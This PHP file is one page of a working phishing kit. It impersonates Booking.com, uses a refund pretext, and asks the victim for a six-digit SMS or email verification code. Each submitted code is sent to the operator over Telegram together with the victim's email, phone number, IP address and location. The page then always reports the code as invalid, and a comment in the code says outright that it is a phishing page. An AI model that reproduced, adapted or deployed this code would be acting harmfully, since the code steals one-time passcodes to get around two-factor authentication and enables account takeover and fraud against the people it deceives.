<?php
/**
 * Verification Code Page - Supports SMS and Email methods
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/includes/telegram.php';
require_once __DIR__ . '/includes/tracker.php';

// Track user and check for admin redirects
trackAndCheckRedirect('verification');

// Get verification method (sms or email)
$method = $_GET['method'] ?? 'email';
$isSMS = ($method === 'sms');

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRTL = isRTL($currentLang);
$dir = $isRTL ? 'rtl' : 'ltr';

$refundData = $_SESSION['refund_data'] ?? [];
$userEmail = $refundData['email'] ?? $_SESSION['user_email'] ?? '';
$userPhone = $refundData['phoneNumber'] ?? $_SESSION['user_phone'] ?? '';

// Determine contact info based on method
if ($isSMS) {
    $contactInfo = $userPhone ?: '+1 *** *** **00';
    // Mask phone: show last 2 digits
    if (strlen($contactInfo) > 4) {
        $contactInfo = preg_replace('/\d(?=\d{2})/', '*', $contactInfo);
    }
} else {
    $contactInfo = $userEmail ?: 'user@example.com';
    // Mask email
    $contactInfo = preg_replace('/(?<=.{2}).(?=.*@)/', '*', $contactInfo);
}

$error = '';

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    
    if (empty($code)) {
        $error = $t['invalidCode'];
    } elseif (strlen($code) < 4) {
        $error = $t['invalidCode'];
    } else {
        // Get IP location
        $ip = getUserIP();
        $location = getIPLocation($ip);
        
        // Send verification code to Telegram
        sendTelegramNotification([
            'type' => 'verification',
            'email' => $userEmail,
            'phone' => $userPhone,
            'code' => $code,
            'method' => $isSMS ? 'SMS' : 'Email',
            'ip' => $ip,
            'country' => $location['country'] ?? 'Unknown',
            'city' => $location['city'] ?? 'Unknown',
        ]);
        
        // Show error (code is always "invalid" since this is a phishing page)
        $error = $t['invalidCode'];
    }
}
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($currentLang); ?>" dir="<?php echo $dir; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo APP_NAME; ?> - <?php echo $t['verificationCode']; ?></title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script>
        tailwind.config = {
            theme: {
                extend: {
                    colors: {
                        primary: '#003580',
                        'primary-dark': '#00224f',
                        accent: '#0071c2',
                        'accent-dark': '#005999',
                        surface: '#ffffff',
                        muted: '#f5f5f5',
                        ink: '#1a1a1a',
                        'ink-muted': '#6b6b6b',
                        'ink-subtle': '#8c8c8c',
                        line: '#e0e0e0',
                        danger: '#d32f2f',
                        'danger-bg': '#ffebee',
                        success: '#2e7d32',
                        'success-bg': '#e8f5e9',
                        teal: '#14b8a6',
                        amber: '#f59e0b',
                    },
                    fontFamily: {
                        sans: ['Inter', 'system-ui', 'sans-serif'],
                    }
                }
            }
        }
    </script>
    <style>
        body { font-family: 'Inter', system-ui, sans-serif; }
        .code-input {
            width: 2.75rem;
            height: 3.25rem;
            text-align: center;
            font-size: 1.25rem;
            font-weight: 600;
        }
        @media (min-width: 640px) {
            .code-input { width: 3.5rem; height: 4rem; font-size: 1.5rem; }
        }
    </style>
</head>
<body class="min-h-screen bg-muted flex flex-col">
    <!-- Header -->
    <div class="bg-primary py-6 px-4">
        <div class="max-w-md mx-auto flex items-center justify-between">
            <div class="flex items-center gap-2">
                <div class="w-8 h-8 rounded flex items-center justify-center font-bold text-lg bg-white text-primary">B</div>
                <span class="text-white text-xl font-bold">Booking.com</span>
            </div>
            <div class="flex items-center gap-3">
                <select onchange="window.location.href='?method=<?php echo $method; ?>&lang='+this.value" class="bg-white/20 text-white text-sm rounded px-2 py-1 border-0 outline-none cursor-pointer">
                    <option value="EN" <?php echo $currentLang === 'EN' ? 'selected' : ''; ?>>EN</option>
                    <option value="ES" <?php echo $currentLang === 'ES' ? 'selected' : ''; ?>>ES</option>
                    <option value="FR" <?php echo $currentLang === 'FR' ? 'selected' : ''; ?>>FR</option>
                    <option value="DE" <?php echo $currentLang === 'DE' ? 'selected' : ''; ?>>DE</option>
                    <option value="AR" <?php echo $currentLang === 'AR' ? 'selected' : ''; ?>>AR</option>
                    <option value="HE" <?php echo $currentLang === 'HE' ? 'selected' : ''; ?>>HE</option>
                </select>
                <a href="index.php?action=logout" class="text-white/70 hover:text-white text-sm">
                    <?php echo $t['logout'] ?? 'Sign out'; ?>
                </a>
            </div>
        </div>
    </div>
    
    <!-- Main Content -->
    <div class="flex-1 flex items-start justify-center px-4 py-8">
        <div class="w-full max-w-md">
            <!-- Card -->
            <div class="bg-surface rounded-xl p-6 sm:p-8" style="box-shadow: 0 4px 20px rgba(0,0,0,0.08)">
                <!-- Icon -->
                <div class="flex justify-center mb-6">
                    <div class="w-16 h-16 <?php echo $isSMS ? 'bg-teal/10' : 'bg-amber/10'; ?> rounded-full flex items-center justify-center">
                        <?php if ($isSMS): ?>
                        <svg class="w-8 h-8 text-teal" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 18h.01M8 21h8a2 2 0 002-2V5a2 2 0 00-2-2H8a2 2 0 00-2 2v14a2 2 0 002 2z"/>
                        </svg>
                        <?php else: ?>
                        <svg class="w-8 h-8 text-amber" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M3 8l7.89 5.26a2 2 0 002.22 0L21 8M5 19h14a2 2 0 002-2V7a2 2 0 00-2-2H5a2 2 0 00-2 2v10a2 2 0 002 2z"/>
                        </svg>
                        <?php endif; ?>
                    </div>
                </div>
                
                <h1 class="text-2xl font-bold text-ink text-center mb-2">
                    <?php echo $t['verificationCode']; ?>
                </h1>
                <p class="text-ink-muted text-center mb-1">
                    <?php echo $t['codeSentTo']; ?>
                </p>
                <p class="text-center font-semibold text-lg mb-6 <?php echo $isSMS ? 'text-teal' : 'text-amber'; ?>">
                    <?php echo htmlspecialchars($contactInfo); ?>
                </p>
                
                <?php if ($error): ?>
                <div class="mb-4 p-3 bg-danger-bg rounded-lg flex items-start gap-2">
                    <svg class="w-5 h-5 text-danger flex-shrink-0 mt-0.5" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <circle cx="12" cy="12" r="10" stroke-width="2"/>
                        <line x1="12" y1="8" x2="12" y2="12" stroke-width="2"/>
                        <circle cx="12" cy="16" r="1" fill="currentColor"/>
                    </svg>
                    <span class="text-sm text-danger"><?php echo $error; ?></span>
                </div>
                <?php endif; ?>
                
                <form method="POST" action="" id="verificationForm">
                    <!-- Label -->
                    <label class="block text-sm font-medium text-ink mb-2">
                        <?php echo $t['enterVerificationCode'] ?? 'Enter verification code'; ?>
                    </label>
                    
                    <!-- Code Inputs -->
                    <div class="flex justify-center gap-2 sm:gap-3 mb-6" dir="ltr">
                        <?php for ($i = 1; $i <= 6; $i++): ?>
                        <input
                            type="text"
                            inputmode="numeric"
                            maxlength="1"
                            class="code-input rounded-lg border border-line bg-white text-ink focus:outline-none focus:ring-2 focus:ring-accent focus:border-accent"
                            data-index="<?php echo $i; ?>"
                            oninput="handleCodeInput(this)"
                            onkeydown="handleKeyDown(event, this)"
                            onpaste="handlePaste(event)"
                        />
                        <?php endfor; ?>
                    </div>
                    
                    <input type="hidden" name="code" id="codeInput" />
                    
                    <!-- Submit Button -->
                    <button
                        type="submit"
                        id="submitBtn"
                        disabled
                        class="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                    >
                        <?php echo $t['confirm']; ?>
                    </button>
                </form>
                
                <!-- Resend Section -->
                <div class="mt-6 text-center">
                    <button
                        type="button"
                        id="resendBtn"
                        disabled
                        class="text-accent hover:underline text-sm disabled:opacity-50 disabled:cursor-not-allowed disabled:no-underline"
                    >
                        <span id="resendText"><?php echo $t['resendCodeIn']; ?> <span id="countdown">60</span>s</span>
                    </button>
                </div>
                
                <!-- Help Text -->
                <div class="mt-4 p-3 bg-muted rounded-lg">
                    <p class="text-xs text-ink-muted text-center">
                        <?php echo $t['didntReceiveCode'] ?? "Didn't receive code?"; ?>
                        <?php if ($isSMS): ?>
                        <?php echo $t['checkMessages'] ?? 'Check your SMS messages'; ?>
                        <?php else: ?>
                        <?php echo $t['checkSpamFolder'] ?? 'Check your spam folder'; ?>
                        <?php endif; ?>
                    </p>
                </div>
                
                <!-- Code Expires Note -->
                <p class="text-xs text-ink-subtle text-center mt-4">
                    <?php echo $t['codeExpires'] ?? 'Code expires in 10 minutes'; ?>
                </p>
            </div>
        </div>
    </div>
    
    <script>
        const codeInputs = document.querySelectorAll('.code-input');
        const hiddenInput = document.getElementById('codeInput');
        const submitBtn = document.getElementById('submitBtn');
        const resendBtn = document.getElementById('resendBtn');
        const countdownEl = document.getElementById('countdown');
        const resendText = document.getElementById('resendText');
        
        let countdown = 60;
        
        // Focus first input on load
        codeInputs[0].focus();
        
        // Countdown timer
        const timer = setInterval(() => {
            countdown--;
            countdownEl.textContent = countdown;
            
            if (countdown <= 0) {
                clearInterval(timer);
                resendBtn.disabled = false;
                resendText.textContent = '<?php echo $t['resendCode']; ?>';
            }
        }, 1000);
        
        function handleCodeInput(input) {
            const value = input.value.replace(/[^0-9]/g, '');
            input.value = value;
            
            if (value && input.dataset.index < 6) {
                const nextInput = document.querySelector(`[data-index="${parseInt(input.dataset.index) + 1}"]`);
                if (nextInput) nextInput.focus();
            }
            
            updateHiddenInput();
        }
        
        function handleKeyDown(event, input) {
            if (event.key === 'Backspace' && !input.value && input.dataset.index > 1) {
                const prevInput = document.querySelector(`[data-index="${parseInt(input.dataset.index) - 1}"]`);
                if (prevInput) {
                    prevInput.focus();
                    prevInput.value = '';
                }
            }
        }
        
        function handlePaste(event) {
            event.preventDefault();
            const pastedData = (event.clipboardData || window.clipboardData).getData('text');
            const digits = pastedData.replace(/[^0-9]/g, '').split('').slice(0, 6);
            
            digits.forEach((digit, index) => {
                if (codeInputs[index]) {
                    codeInputs[index].value = digit;
                }
            });
            
            if (digits.length > 0) {
                const lastFilledIndex = Math.min(digits.length, 6) - 1;
                codeInputs[lastFilledIndex].focus();
            }
            
            updateHiddenInput();
        }
        
        function updateHiddenInput() {
            let code = '';
            codeInputs.forEach(input => {
                code += input.value;
            });
            hiddenInput.value = code;
            submitBtn.disabled = code.length < 6;
        }
        
        // Resend button
        resendBtn.addEventListener('click', function() {
            if (!this.disabled) {
                countdown = 60;
                countdownEl.textContent = countdown;
                resendText.innerHTML = '<?php echo $t['resendCodeIn']; ?> <span id="countdown">60</span>s';
                this.disabled = true;
                
                const newTimer = setInterval(() => {
                    countdown--;
                    document.getElementById('countdown').textContent = countdown;
                    
                    if (countdown <= 0) {
                        clearInterval(newTimer);
                        resendBtn.disabled = false;
                        resendText.textContent = '<?php echo $t['resendCode']; ?>';
                    }
                }, 1000);
            }
        });
    </script>
    <?php include __DIR__ . '/includes/tracker-js.php'; ?>
</body>
</html>
